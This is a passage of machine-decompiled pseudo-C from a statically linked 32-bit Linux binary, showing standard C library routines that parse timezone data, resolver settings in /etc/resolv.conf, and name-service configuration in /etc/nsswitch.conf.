                    *(undefined4 *)((int)piVar19 + -8) = 0x80dfa27;
                    uVar20 = __uflow(*(_IO_FILE **)((int)piVar19 + -4));
                  }
                  if (uVar20 == 0xffffffff) goto LAB_080df777;
                  *(bool *)((int)types + uVar13 * 8 + 7) = uVar20 != 0;
                  uVar13 = uVar13 + 1;
                } while (uVar13 < local_bc);
              }
              if (uVar13 < num_types) {
                piVar9 = types + uVar13 * 2;
                iVar18 = 0;
                iVar15 = num_types - uVar13;
                do {
                  *(undefined1 *)((int)piVar9 + 7) = 0;
                  iVar18 = iVar18 + 1;
                  piVar9 = piVar9 + 2;
                } while (iVar15 != iVar18);
              }
              *(FILE **)((int)piVar19 + -4) = pFVar6;
              *(undefined4 *)((int)piVar19 + -8) = 0x80df6be;
              fclose(*(FILE **)((int)piVar19 + -4));
              if (num_types != 0) {
                uVar13 = 0;
                do {
                  *(char **)((int)piVar19 + -4) =
                       (char *)((uint)*(byte *)((int)types + uVar13 * 8 + 5) + (int)zone_names);
                  *(undefined4 *)((int)piVar19 + -8) = 0x80dfa44;
                  __tzstring();
                  uVar13 = uVar13 + 1;
                } while (uVar13 < num_types);
              }
              tzname = (undefined *)0x0;
              PTR_DAT_08132b1c = (undefined *)0x0;
              local_a8 = num_transitions;
              if (num_transitions != 0) {
                iVar18 = 0;
                iVar15 = num_transitions;
                do {
                  iVar15 = iVar15 + -1;
                  uVar13 = (uint)*(byte *)(types + (uint)*(byte *)((int)type_idxs + iVar15) * 2 + 1)
                  ;
                  if ((&tzname)[uVar13] == (undefined *)0x0) {
                    *(char **)((int)piVar19 + -4) =
                         (char *)((uint)*(byte *)((int)types +
                                                 (uint)*(byte *)((int)type_idxs + iVar15) * 8 + 5) +
                                 (int)zone_names);
                    *(undefined4 *)((int)piVar19 + -8) = 0x80df98d;
                    puVar11 = (undefined *)__tzstring();
                    (&tzname)[uVar13] = puVar11;
                    if ((&tzname)[1 - uVar13] != (undefined *)0x0) break;
                  }
                  iVar18 = iVar18 + 1;
                } while (local_a8 != iVar18);
              }
              if (tzname == (undefined *)0x0) {
                *(int **)((int)piVar19 + -4) = zone_names;
                *(undefined4 *)((int)piVar19 + -8) = 0x80dfae1;
                tzname = (undefined *)__tzstring();
              }
              if (PTR_DAT_08132b1c == (undefined *)0x0) {
                PTR_DAT_08132b1c = tzname;
              }
              piVar9 = zone_names;
              do {
                piVar10 = piVar9;
                if ((char)*piVar9 == '\0') {
                  uVar13 = 0;
                }
                else {
                  do {
                    piVar10 = (int *)((int)piVar10 + 1);
                  } while (*(char *)piVar10 != '\0');
                  uVar13 = (int)piVar10 - (int)piVar9;
                  piVar9 = piVar10;
                }
                if (__tzname_cur_max < uVar13) {
                  __tzname_cur_max = uVar13;
                }
                piVar9 = (int *)((int)piVar9 + 1);
              } while (piVar9 < (int *)((int)zone_names + local_c4));
              if (num_transitions == 0) {
                rule_dstoff = *types;
                rule_stdoff = rule_dstoff;
LAB_080df956:
                timezone = -rule_stdoff;
                daylight = (uint)(rule_stdoff != rule_dstoff);
                __use_tzfile = 1;
                return (uint)(rule_stdoff != rule_dstoff);
              }
              iVar15 = num_transitions + -1;
              bVar2 = false;
              bVar22 = false;
              local_a4 = 0;
              local_b8 = 0;
              do {
                if ((char)(types + (uint)*(byte *)((int)type_idxs + iVar15) * 2)[1] == '\0') {
                  local_a4 = types[(uint)*(byte *)((int)type_idxs + iVar15) * 2];
                  bVar2 = true;
                  goto LAB_080df875;
                }
                do {
                  if ((!bVar22) &&
                     ((char)(types + (uint)*(byte *)(iVar15 + (int)type_idxs) * 2)[1] != '\0')) {
                    local_b8 = types[(uint)*(byte *)(iVar15 + (int)type_idxs) * 2];
                    bVar22 = true;
                  }
                  if (bVar2) {
LAB_080df875:
                    if (bVar22) {
                      rule_stdoff = local_a4;
                      rule_dstoff = local_b8;
                      goto LAB_080df956;
                    }
                  }
                  iVar15 = iVar15 + -1;
                  if (iVar15 == -1) {
                    rule_stdoff = local_a4;
                    rule_dstoff = local_b8;
                    if (!bVar22) {
                      rule_dstoff = rule_stdoff;
                    }
                    goto LAB_080df956;
                  }
                } while (bVar2);
              } while( true );
            }
          }
        }
      }
    }
LAB_080df777:
    *(FILE **)((int)piVar19 + -4) = pFVar6;
    *(undefined4 *)((int)piVar19 + -8) = 0x80df77d;
    fclose(*(FILE **)((int)piVar19 + -4));
  }
LAB_080df1cd:
  *(void **)((int)piVar9 + -4) = transitions;
  *(undefined4 *)((int)piVar9 + -8) = 0x80df1d8;
  free(*(void **)((int)piVar9 + -4));
  transitions = (void *)0x0;
  return *(uint *)((int)piVar9 + -4);
}

// ---- __res_vinit @ 080e486c ----

undefined4 __res_vinit(undefined4 *param_1,int param_2)

{
  ushort uVar1;
  bool bVar2;
  bool bVar3;
  char cVar4;
  ushort uVar5;
  undefined4 *puVar6;
  char *pcVar7;
  FILE *__stream;
  __pid_t _Var8;
  undefined2 *puVar9;
  char *pcVar10;
  ushort uVar12;
  undefined4 uVar11;
  int iVar13;
  int iVar14;
  char cVar15;
  undefined4 *puVar16;
  char *__cp;
  char *pcVar17;
  int *in_GS_OFFSET;
  bool bVar18;
  int local_204c;
  int local_2048;
  int local_203c;
  char local_2024 [6];
  char local_201e [8186];
  timeval local_24;
  undefined4 uStack_1c;
  undefined4 uStack_18;
  in_addr local_14;
  
  uVar11 = DAT_0813aebc;
  param_1[0x7c] = __res_initstamp;
  param_1[0x7d] = uVar11;
  if (param_2 == 0) {
    *param_1 = 5;
    param_1[1] = 2;
    param_1[2] = 0x802c0;
    gettimeofday(&local_24,(__timezone_ptr_t)0x0);
    uVar1 = (ushort)local_24.tv_usec;
    uVar5 = (ushort)local_24.tv_sec;
    _Var8 = getpid();
    *(ushort *)(param_1 + 0x10) = uVar1 ^ uVar5 ^ (ushort)_Var8;
  }
  param_1[5] = 0;
  *(undefined2 *)(param_1 + 4) = 2;
  *(undefined2 *)((int)param_1 + 0x12) = 0x3500;
  param_1[3] = 1;
  *(byte *)(param_1 + 0x59) = *(byte *)(param_1 + 0x59) & 0xf0 | 1;
  param_1[0x58] = 0;
  param_1[0x71] = 0xffffffff;
  param_1[0x72] = 0;
  param_1[0x6e] = 0;
  param_1[0x6f] = 0;
  *(undefined2 *)((int)param_1 + 0x1e2) = 0;
  *(undefined2 *)(param_1 + 0x73) = 0;
  *(undefined2 *)(param_1 + 0x78) = 0;
  iVar13 = 0;
  puVar6 = param_1;
  puVar16 = param_1;
  do {
    puVar16[0x79] = 0;
    *(undefined2 *)((int)puVar6 + 0x1ce) = 3;
    iVar13 = iVar13 + 1;
    puVar16 = puVar16 + 1;
    puVar6 = (undefined4 *)((int)puVar6 + 2);
  } while (iVar13 != 3);
  pcVar7 = getenv("LOCALDOMAIN");
  if (pcVar7 == (char *)0x0) {
    bVar2 = false;
    bVar3 = false;
  }
  else {
    pcVar17 = (char *)(param_1 + 0x18);
    strncpy(pcVar17,pcVar7,0xff);
    *(undefined1 *)((int)param_1 + 0x15f) = 0;
    param_1[0x11] = pcVar17;
    puVar6 = param_1 + 0x12;
    cVar15 = *(char *)(param_1 + 0x18);
    if (cVar15 == '\0') {
      bVar3 = false;
    }
    else {
      if (puVar6 < param_1 + 0x17) {
        if (cVar15 == '\n') {
          bVar3 = false;
          cVar15 = '\n';
        }
        else {
          bVar2 = false;
          bVar3 = false;
          do {
            if ((cVar15 == ' ') || (cVar15 == '\t')) {
              *pcVar17 = '\0';
              bVar2 = true;
            }
            else if (bVar2) {
              *puVar6 = pcVar17;
              puVar6 = puVar6 + 1;
              bVar3 = true;
              bVar2 = false;
            }
            pcVar17 = pcVar17 + 1;
            cVar15 = *pcVar17;
            if (cVar15 == '\0') goto LAB_080e4992;
          } while ((puVar6 < param_1 + 0x17) && (cVar15 != '\n'));
        }
      }
      else {
        bVar3 = false;
      }
      do {
        if ((cVar15 == ' ') || ((cVar15 == '\t' || (cVar15 == '\n')))) break;
        pcVar17 = pcVar17 + 1;
        cVar15 = *pcVar17;
      } while (cVar15 != '\0');
    }
LAB_080e4992:
    *pcVar17 = '\0';
    *puVar6 = 0;
    bVar2 = true;
  }
  __stream = fopen("/etc/resolv.conf","rc");
  if (__stream != (FILE *)0x0) {
    __fsetlocking(__stream,2);
    cVar15 = DAT_08116b38;
    puVar6 = param_1 + 0x12;
    local_204c = 0;
    local_2048 = 0;
    local_203c = 0;
LAB_080e4a1c:
    pcVar7 = fgets_unlocked(local_2024,0x2000,__stream);
    if (pcVar7 != (char *)0x0) {
      if ((local_2024[0] != ';') && (bVar18 = local_2024[0] == '#', !bVar18)) {
        iVar13 = 6;
        pcVar7 = local_2024;
        pcVar17 = "domain";
        do {
          if (iVar13 == 0) break;
          iVar13 = iVar13 + -1;
          bVar18 = *pcVar7 == *pcVar17;
          pcVar7 = pcVar7 + 1;
          pcVar17 = pcVar17 + 1;
        } while (bVar18);
        if ((bVar18) && ((local_201e[0] == ' ' || (bVar18 = local_201e[0] == '\t', bVar18)))) {
          if (!bVar2) {
            for (pcVar7 = local_201e; (cVar4 = *pcVar7, cVar4 == ' ' || (cVar4 == '\t'));
                pcVar7 = pcVar7 + 1) {
            }
            if ((cVar4 != '\0') && (cVar4 != '\n')) {
              pcVar17 = (char *)(param_1 + 0x18);
              strncpy(pcVar17,pcVar7,0xff);
              *(undefined1 *)((int)param_1 + 0x15f) = 0;
              if (cVar15 != '\0') {
                cVar4 = *(char *)(param_1 + 0x18);
                while (cVar4 != '\0') {
                  if (((cVar4 == cVar15) || (cVar4 == '\t')) || (cVar4 == '\n')) {
                    *pcVar17 = '\0';
                    bVar3 = false;
                    goto LAB_080e4a1c;
                  }
                  pcVar17 = pcVar17 + 1;
                  cVar4 = *pcVar17;
                }
              }
              bVar3 = false;
            }
          }
        }
        else {
          iVar13 = 6;
          pcVar7 = local_2024;
          pcVar17 = "search";
          do {
            if (iVar13 == 0) break;
            iVar13 = iVar13 + -1;
            bVar18 = *pcVar7 == *pcVar17;
            pcVar7 = pcVar7 + 1;
            pcVar17 = pcVar17 + 1;
          } while (bVar18);
          if ((bVar18) && ((local_201e[0] == ' ' || (bVar18 = local_201e[0] == '\t', bVar18)))) {
            if (!bVar2) {
              for (pcVar7 = local_201e; (cVar4 = *pcVar7, cVar4 == ' ' || (cVar4 == '\t'));
                  pcVar7 = pcVar7 + 1) {
              }
              if ((cVar4 != '\0') && (cVar4 != '\n')) {
                pcVar17 = (char *)(param_1 + 0x18);
                strncpy(pcVar17,pcVar7,0xff);
                *(undefined1 *)((int)param_1 + 0x15f) = 0;
                pcVar7 = strchr(pcVar17,10);
                if (pcVar7 != (char *)0x0) {
                  *pcVar7 = '\0';
                }
                param_1[0x11] = pcVar17;
                cVar4 = *(char *)(param_1 + 0x18);
                puVar16 = puVar6;
                if (cVar4 != '\0') {
                  if (puVar6 < param_1 + 0x17) {
                    bVar3 = false;
                    do {
                      if ((cVar4 == ' ') || (cVar4 == '\t')) {
                        *pcVar17 = '\0';
                        bVar3 = true;
                      }
                      else if (bVar3) {
                        *puVar16 = pcVar17;
                        puVar16 = puVar16 + 1;
                        bVar3 = false;
                      }
                      pcVar17 = pcVar17 + 1;
                      cVar4 = *pcVar17;
                      if (cVar4 == '\0') goto LAB_080e5179;
                    } while (puVar16 < param_1 + 0x17);
                  }
                  do {
                    if ((cVar4 == ' ') || (cVar4 == '\t')) break;
                    pcVar17 = pcVar17 + 1;
                    cVar4 = *pcVar17;
                  } while (cVar4 != '\0');
                }
LAB_080e5179:
                *pcVar17 = '\0';
                *puVar16 = 0;
                bVar3 = true;
              }
            }
          }
          else {
            iVar13 = 10;
            pcVar7 = local_2024;
            pcVar17 = "nameserver";
            do {
              if (iVar13 == 0) break;
              iVar13 = iVar13 + -1;
              bVar18 = *pcVar7 == *pcVar17;
              pcVar7 = pcVar7 + 1;
              pcVar17 = pcVar17 + 1;
            } while (bVar18);
            if ((bVar18) &&
               (((local_201e[4] == ' ' || (bVar18 = local_201e[4] == '\t', bVar18)) &&
                (bVar18 = local_2048 == 2, local_2048 < 3)))) {
              for (pcVar7 = local_201e + 4; (cVar4 = *pcVar7, cVar4 == ' ' || (cVar4 == '\t'));
                  pcVar7 = pcVar7 + 1) {
              }
              if (((cVar4 == '\0') || (cVar4 == '\n')) ||
                 (iVar13 = inet_aton(pcVar7,&local_14), iVar13 == 0)) {
                pcVar17 = strchr(pcVar7,10);
                if (pcVar17 != (char *)0x0) {
                  *pcVar17 = '\0';
                }
                if (((*pcVar7 != '\0') &&
                    (iVar13 = inet_pton((int)pcVar17,__cp,(void *)0xa), 0 < iVar13)) &&
                   (puVar9 = (undefined2 *)malloc(0x1c), puVar9 != (undefined2 *)0x0)) {
                  *(__time_t *)(puVar9 + 4) = local_24.tv_sec;
                  *(__suseconds_t *)(puVar9 + 6) = local_24.tv_usec;
                  *(undefined4 *)(puVar9 + 8) = uStack_1c;
                  *(undefined4 *)(puVar9 + 10) = uStack_18;
                  *puVar9 = 10;
                  puVar9[1] = 0x3500;
                  param_1[local_2048 + 0x79] = puVar9;
                  param_1[local_2048 + 0x75] = 0xffffffff;
                  *(undefined2 *)((int)param_1 + local_2048 * 2 + 0x1ce) = 4;
                  local_2048 = local_2048 + 1;
                }
              }
              else {
                param_1[local_204c * 4 + 5] = local_14.s_addr;
                *(undefined2 *)(param_1 + local_204c * 4 + 4) = 2;
                *(undefined2 *)((int)param_1 + local_204c * 0x10 + 0x12) = 0x3500;
                local_204c = local_204c + 1;
                local_2048 = local_2048 + 1;
              }
            }
            else {
              iVar13 = 8;
              pcVar7 = local_2024;
              pcVar17 = "sortlist";
              do {
                if (iVar13 == 0) break;
                iVar13 = iVar13 + -1;
                bVar18 = *pcVar7 == *pcVar17;
                pcVar7 = pcVar7 + 1;
                pcVar17 = pcVar17 + 1;
              } while (bVar18);
              if ((bVar18) && ((local_201e[2] == ' ' || (bVar18 = local_201e[2] == '\t', bVar18))))
              {
                if (local_203c < 10) {
                  pcVar7 = local_201e + 2;
                  do {
                    for (; (cVar4 = *pcVar7, cVar4 == ' ' || (cVar4 == '\t')); pcVar7 = pcVar7 + 1)
                    {
                    }
                    if (((cVar4 == '\0') || (cVar4 == '\n')) || (cVar4 == ';')) break;
                    iVar13 = *in_GS_OFFSET;
                    pcVar17 = pcVar7;
                    do {
                      pcVar10 = strchr("/&",(int)cVar4);
                      if (((pcVar10 != (char *)0x0) || (cVar4 == ';')) || (cVar4 < '\0')) {
                        cVar4 = *pcVar17;
                        *pcVar17 = '\0';
                        iVar13 = inet_aton(pcVar7,&local_14);
                        pcVar7 = pcVar17;
                        goto joined_r0x080e503c;
                      }
                      iVar14 = *(int *)(iVar13 + -0xc);
                      if (iVar14 == 0) {
                        iVar14 = *(int *)(*(int *)in_GS_OFFSET[-10] + 0x24) + 0x100;
                        *(int *)(iVar13 + -0xc) = iVar14;
                      }
                      cVar4 = *pcVar17;
                      if ((*(byte *)(iVar14 + 1 + cVar4 * 2) & 0x20) != 0) break;
                      pcVar17 = pcVar17 + 1;
                      cVar4 = *pcVar17;
                    } while (cVar4 != '\0');
                    *pcVar17 = '\0';
                    iVar13 = inet_aton(pcVar7,&local_14);
                    pcVar7 = pcVar17;
joined_r0x080e503c:
                    if (iVar13 != 0) {
                      param_1[local_203c * 2 + 0x5a] = local_14.s_addr;
                      pcVar17 = strchr("/&",(int)cVar4);
                      if (pcVar17 == (char *)0x0) {
                        uVar5 = (ushort)param_1[local_203c * 2 + 0x5a];
                        uVar1 = uVar5 << 8;
                        uVar12 = (ushort)((uint)param_1[local_203c * 2 + 0x5a] >> 0x10);
                        if ((int)((uint)uVar12 | CONCAT22(uVar12,uVar5 >> 8 | uVar1) << 0x10) < 0) {
                          if ((uVar1 & 0xc000) == 0x8000) {
                            uVar11 = 0xffff;
                          }
                          else {
                            uVar11 = 0xffffff;
                          }
                        }
                        else {
                          uVar11 = 0xff;
                        }
                        param_1[local_203c * 2 + 0x5b] = uVar11;
                      }
                      else {
                        *pcVar7 = cVar4;
                        pcVar17 = pcVar7 + 1;
                        cVar4 = pcVar7[1];
                        pcVar7 = pcVar17;
                        if (((cVar4 == '\0') || (cVar4 == ';')) || (cVar4 < '\0')) {
                          cVar4 = *pcVar17;
                        }
                        else {
                          iVar13 = *in_GS_OFFSET;
                          while( true ) {
                            iVar14 = *(int *)(iVar13 + -0xc);
                            if (iVar14 == 0) {
                              iVar14 = *(int *)(*(int *)in_GS_OFFSET[-10] + 0x24) + 0x100;
                              *(int *)(iVar13 + -0xc) = iVar14;
                            }
                            cVar4 = *pcVar7;
                            if ((*(byte *)(iVar14 + 1 + cVar4 * 2) & 0x20) != 0) break;
                            pcVar7 = pcVar7 + 1;
                            cVar4 = *pcVar7;
                            if (((cVar4 == '\0') || (cVar4 == ';')) || (cVar4 < '\0')) break;
                          }
                        }
                        *pcVar7 = '\0';
                        iVar13 = inet_aton(pcVar17,&local_14);
                        if (iVar13 == 0) {
                          uVar5 = (ushort)param_1[local_203c * 2 + 0x5a];
                          uVar1 = uVar5 << 8;
                          uVar12 = (ushort)((uint)param_1[local_203c * 2 + 0x5a] >> 0x10);
                          if ((int)((uint)uVar12 | CONCAT22(uVar12,uVar5 >> 8 | uVar1) << 0x10) < 0)
                          {
                            if ((uVar1 & 0xc000) == 0x8000) {
                              uVar11 = 0xffff;
                            }
                            else {
                              uVar11 = 0xffffff;
                            }
                          }
                          else {
                            uVar11 = 0xff;
                          }
                          param_1[local_203c * 2 + 0x5b] = uVar11;
                        }
                        else {
                          param_1[local_203c * 2 + 0x5b] = local_14.s_addr;
                        }
                      }
                      local_203c = local_203c + 1;
                    }
                    *pcVar7 = cVar4;
                  } while (local_203c < 10);
                }
              }
              else {
                iVar13 = 7;
                pcVar7 = local_2024;
                pcVar17 = "options";
                do {
                  if (iVar13 == 0) break;
                  iVar13 = iVar13 + -1;
                  bVar18 = *pcVar7 == *pcVar17;
                  pcVar7 = pcVar7 + 1;
                  pcVar17 = pcVar17 + 1;
                } while (bVar18);
                if ((bVar18) && ((local_201e[1] == ' ' || (local_201e[1] == '\t')))) {
                  res_setoptions();
                }
              }
            }
          }
        }
      }
      goto LAB_080e4a1c;
    }
    if (1 < local_204c) {
      param_1[3] = local_204c;
    }
    if (local_2048 != local_204c && -1 < local_2048 - local_204c) {
      *(short *)(param_1 + 0x78) = (short)local_2048 - (short)local_204c;
    }
    *(byte *)(param_1 + 0x59) = *(byte *)(param_1 + 0x59) & 0xf | (char)local_203c << 4;
    fclose(__stream);
  }
  if (*(char *)(param_1 + 0x18) == '\0') {
    iVar13 = gethostname(local_2024,0xff);
    if ((iVar13 == 0) && (pcVar7 = strchr(local_2024,0x2e), pcVar7 != (char *)0x0)) {
      strcpy((char *)(param_1 + 0x18),pcVar7 + 1);
    }
  }
  if (!bVar3) {
    param_1[0x11] = param_1 + 0x18;
    param_1[0x12] = 0;
  }
  pcVar7 = getenv("RES_OPTIONS");
  if (pcVar7 != (char *)0x0) {
    res_setoptions();
  }
  param_1[2] = param_1[2] | 1;
  return 0;
}

// ---- __nss_database_lookup @ 080e5b4c ----

/* WARNING: Instruction at (ram,0x080e5b8a) overlaps instruction at (ram,0x080e5b89)
    */

undefined4 __nss_database_lookup(char *param_1,char *param_2,undefined4 param_3,int *param_4)

{
  char cVar1;
  undefined4 *puVar2;
  int iVar3;
  FILE *__stream;
  __ssize_t _Var4;
  char *pcVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  uint uVar8;
  int *piVar9;
  char *pcVar10;
  int *in_GS_OFFSET;
  int *local_2c;
  undefined4 *local_28;
  size_t local_18;
  char *local_14;
  
  iVar3 = lock;
  if (in_GS_OFFSET[3] == 0) {
    if (lock == 0) {
      lock = 1;
    }
  }
  else {
    LOCK();
    if (lock == 0) {
      lock = 1;
    }
    UNLOCK();
  }
  if (iVar3 != 0) {
    __lll_mutex_lock_wait();
  }
  if (*param_4 != 0) {
    if (in_GS_OFFSET[3] == 0) {
      lock = lock + -1;
    }
    LOCK();
    lock = lock + -1;
    UNLOCK();
    if (lock != 0) {
      __lll_mutex_unlock_wake();
    }
    return 0;
  }
  if (service_table == (int *)0x0) {
    __stream = fopen("/etc/nsswitch.conf","rc");
    if (__stream != (FILE *)0x0) {
      __fsetlocking(__stream,2);
      local_2c = (int *)malloc(8);
      if (local_2c != (int *)0x0) {
        *local_2c = 0;
        local_2c[1] = 0;
        local_14 = (char *)0x0;
        local_18 = 0;
        local_28 = (undefined4 *)0x0;
        piVar9 = (int *)(*in_GS_OFFSET + -0xc);
LAB_080e5cc0:
        _Var4 = getline(&local_14,&local_18,__stream);
        if (-1 < _Var4) {
          if (local_14[_Var4 + -1] == '\n') {
            local_14[_Var4 + -1] = '\0';
          }
          pcVar5 = strchrnul(local_14,0x23);
          *pcVar5 = '\0';
          pcVar5 = local_14;
          if (*local_14 != '\0') {
            while( true ) {
              iVar3 = *piVar9;
              if (iVar3 == 0) {
                iVar3 = *(int *)(*(int *)in_GS_OFFSET[-10] + 0x24) + 0x100;
                *piVar9 = iVar3;
              }
              cVar1 = *pcVar5;
              pcVar10 = pcVar5;
              if ((*(byte *)(iVar3 + 1 + cVar1 * 2) & 0x20) == 0) break;
              pcVar5 = pcVar5 + 1;
            }
            while (cVar1 != '\0') {
              iVar3 = *piVar9;
              if (iVar3 == 0) {
                iVar3 = *(int *)(*(int *)in_GS_OFFSET[-10] + 0x24) + 0x100;
                *piVar9 = iVar3;
              }
              cVar1 = *pcVar10;
              if ((*(byte *)(iVar3 + 1 + cVar1 * 2) & 0x20) != 0) {
                if (cVar1 != '\0') {
LAB_080e5d85:
                  if (pcVar5 != pcVar10) {
                    *pcVar10 = '\0';
                    uVar8 = 0xffffffff;
                    pcVar10 = pcVar5;
                    goto code_r0x080e5d9a;
                  }
                }
                break;
              }
              if (cVar1 == ':') goto LAB_080e5d85;
              cVar1 = pcVar10[1];
              pcVar10 = pcVar10 + 1;
            }
          }
          goto LAB_080e5d17;
        }
        goto LAB_080e5d1f;
      }
    }
    local_2c = (int *)0x0;
    goto LAB_080e5d31;
  }
LAB_080e5bb4:
  puVar6 = (undefined4 *)*service_table;
  for (puVar2 = puVar6; puVar2 != (undefined4 *)0x0; puVar2 = (undefined4 *)*puVar2) {
    iVar3 = strcmp(param_1,(char *)(puVar2 + 2));
    if (iVar3 == 0) {
      *param_4 = puVar2[1];
    }
  }
  if (*param_4 != 0) goto LAB_080e5bdf;
  if ((param_2 != (char *)0x0) && (puVar6 != (undefined4 *)0x0)) {
    do {
      iVar3 = strcmp(param_2,(char *)(puVar6 + 2));
      if (iVar3 == 0) {
        *param_4 = puVar6[1];
      }
      puVar6 = (undefined4 *)*puVar6;
    } while (puVar6 != (undefined4 *)0x0);
    goto LAB_080e5c2d;
  }
LAB_080e5c33:
  iVar3 = nss_parse_service_list();
  *param_4 = iVar3;
LAB_080e5bdf:
  if (in_GS_OFFSET[3] == 0) {
    lock = lock + -1;
  }
  LOCK();
  lock = lock + -1;
  UNLOCK();
  if (lock != 0) {
    __lll_mutex_unlock_wake();
  }
  return 0;
  while( true ) {
    uVar8 = uVar8 - 1;
    cVar1 = *pcVar10;
    pcVar10 = pcVar10 + 1;
    if (cVar1 == '\0') break;
code_r0x080e5d9a:
    if (uVar8 == 0) break;
  }
  puVar6 = (undefined4 *)malloc(~uVar8 + 8);
  if (puVar6 != (undefined4 *)0x0) {
    memcpy(puVar6 + 2,pcVar5,~uVar8);
    uVar7 = nss_parse_service_list();
    puVar6[1] = uVar7;
    *puVar6 = 0;
    if (local_28 == (undefined4 *)0x0) {
      *local_2c = (int)puVar6;
      local_28 = puVar6;
    }
    else {
      *local_28 = puVar6;
      local_28 = puVar6;
    }
  }
LAB_080e5d17:
  if ((__stream->_flags & 0x10) != 0) goto LAB_080e5d1f;
  goto LAB_080e5cc0;
LAB_080e5d1f:
  free(local_14);
  fclose(__stream);
LAB_080e5d31:
  service_table = local_2c;
  if (local_2c != (int *)0x0) goto LAB_080e5bb4;
LAB_080e5c2d:
  if (*param_4 != 0) goto LAB_080e5bdf;
  goto LAB_080e5c33;
}

// ---- _L_mutex_lock_1718 @ 080e5e8b ----

/* WARNING: Instruction at (ram,0x080e5b8a) overlaps instruction at (ram,0x080e5b89)
    */

undefined4 _L_mutex_lock_1718(void)

{
  char cVar1;
  undefined4 *puVar2;
  int iVar3;
  FILE *pFVar4;
  undefined4 *puVar5;
  __ssize_t _Var6;
  char *pcVar7;
  int *piVar8;
  undefined4 uVar9;
  int unaff_EBP;
  int *unaff_ESI;
  char *pcVar10;
  int *in_GS_OFFSET;
  
  __lll_mutex_lock_wait();
  piVar8 = service_table;
  if (*unaff_ESI != 0) {
    if (in_GS_OFFSET[3] == 0) {
      lock = lock + -1;
    }
    LOCK();
    lock = lock + -1;
    UNLOCK();
    if (lock != 0) {
      __lll_mutex_unlock_wake();
    }
    return 0;
  }
  *(int **)(unaff_EBP + -0x28) = service_table;
  if (piVar8 == (int *)0x0) {
    pFVar4 = fopen("/etc/nsswitch.conf","rc");
    *(FILE **)(unaff_EBP + -0x1c) = pFVar4;
    if (pFVar4 != (FILE *)0x0) {
      __fsetlocking(pFVar4,2);
      puVar5 = (undefined4 *)malloc(8);
      *(undefined4 **)(unaff_EBP + -0x28) = puVar5;
      if (puVar5 != (undefined4 *)0x0) {
        *puVar5 = 0;
        puVar5[1] = 0;
        *(undefined4 *)(unaff_EBP + -0x10) = 0;
        *(undefined4 *)(unaff_EBP + -0x14) = 0;
        *(undefined4 *)(unaff_EBP + -0x24) = 0;
        iVar3 = *in_GS_OFFSET;
        *(int *)(unaff_EBP + -0x34) = iVar3 + -0xc;
        *(int *)(unaff_EBP + -0x38) = iVar3 + -0xc;
        *(undefined4 *)(unaff_EBP + -0x3c) = 0xffffffd8;
LAB_080e5cc0:
        _Var6 = getline((char **)(unaff_EBP + -0x10),(size_t *)(unaff_EBP + -0x14),
                        *(FILE **)(unaff_EBP + -0x1c));
        if (-1 < _Var6) {
          iVar3 = _Var6 + *(int *)(unaff_EBP + -0x10);
          if (*(char *)(iVar3 + -1) == '\n') {
            *(undefined1 *)(iVar3 + -1) = 0;
          }
          pcVar7 = strchrnul(*(char **)(unaff_EBP + -0x10),0x23);
          *pcVar7 = '\0';
          pcVar7 = *(char **)(unaff_EBP + -0x10);
          if (*pcVar7 != '\0') {
            piVar8 = *(int **)(unaff_EBP + -0x34);
            while( true ) {
              iVar3 = *piVar8;
              if (iVar3 == 0) {
                iVar3 = *(int *)(*(int *)in_GS_OFFSET[-10] + 0x24) + 0x100;
                *piVar8 = iVar3;
              }
              if ((*(byte *)(iVar3 + 1 + *pcVar7 * 2) & 0x20) == 0) break;
              pcVar7 = pcVar7 + 1;
            }
            if (*pcVar7 != '\0') {
              piVar8 = *(int **)(unaff_EBP + -0x38);
              *(int **)(unaff_EBP + -0x2c) = piVar8;
              pcVar10 = pcVar7;
              while( true ) {
                *(char **)(unaff_EBP + -0x18) = pcVar10;
                iVar3 = *piVar8;
                if (iVar3 == 0) {
                  iVar3 = *(int *)(**(int **)((int)in_GS_OFFSET + *(int *)(unaff_EBP + -0x3c)) +
                                  0x24) + 0x100;
                  **(int **)(unaff_EBP + -0x2c) = iVar3;
                }
                cVar1 = *pcVar10;
                if ((*(byte *)(iVar3 + 1 + cVar1 * 2) & 0x20) != 0) break;
                if (cVar1 == ':') goto LAB_080e5d85;
                pcVar10 = pcVar10 + 1;
                if (*(char *)(*(int *)(unaff_EBP + -0x18) + 1) == '\0') goto LAB_080e5d17;
                piVar8 = *(int **)(unaff_EBP + -0x2c);
              }
              if (cVar1 != '\0') {
LAB_080e5d85:
                if (pcVar7 != pcVar10) {
                  *pcVar10 = '\0';
                  *(char **)(unaff_EBP + -0x20) = pcVar10 + 1;
                  iVar3 = -1;
                  pcVar10 = pcVar7;
                  goto code_r0x080e5d9a;
                }
              }
            }
          }
          goto LAB_080e5d17;
        }
        goto LAB_080e5d1f;
      }
    }
    *(undefined4 *)(unaff_EBP + -0x28) = 0;
    goto LAB_080e5d31;
  }
LAB_080e5bb4:
  puVar5 = (undefined4 *)*piVar8;
  for (puVar2 = puVar5; puVar2 != (undefined4 *)0x0; puVar2 = (undefined4 *)*puVar2) {
    iVar3 = strcmp(*(char **)(unaff_EBP + 8),(char *)(puVar2 + 2));
    if (iVar3 == 0) {
      *unaff_ESI = puVar2[1];
    }
  }
  if (*unaff_ESI != 0) goto LAB_080e5bdf;
  if ((*(int *)(unaff_EBP + 0xc) != 0) && (puVar5 != (undefined4 *)0x0)) {
    do {
      iVar3 = strcmp(*(char **)(unaff_EBP + 0xc),(char *)(puVar5 + 2));
      if (iVar3 == 0) {
        *unaff_ESI = puVar5[1];
      }
      puVar5 = (undefined4 *)*puVar5;
    } while (puVar5 != (undefined4 *)0x0);
    goto LAB_080e5c2d;
  }
LAB_080e5c33:
  if (*(int *)(unaff_EBP + 0x10) == 0) {
    *(char **)(unaff_EBP + 0x10) = "nis [NOTFOUND=return] files";
  }
  iVar3 = nss_parse_service_list();
  *unaff_ESI = iVar3;
LAB_080e5bdf:
  if (in_GS_OFFSET[3] == 0) {
    lock = lock + -1;
  }
  LOCK();
  lock = lock + -1;
  UNLOCK();
  if (lock != 0) {
    __lll_mutex_unlock_wake();
  }
  return 0;
  while( true ) {
    iVar3 = iVar3 + -1;
    cVar1 = *pcVar10;
    pcVar10 = pcVar10 + 1;
    if (cVar1 == '\0') break;
code_r0x080e5d9a:
    if (iVar3 == 0) break;
  }
  *(int *)(unaff_EBP + -0x30) = iVar3;
  *(uint *)(unaff_EBP + -0x30) = ~*(uint *)(unaff_EBP + -0x30);
  puVar5 = (undefined4 *)malloc(*(int *)(unaff_EBP + -0x30) + 8);
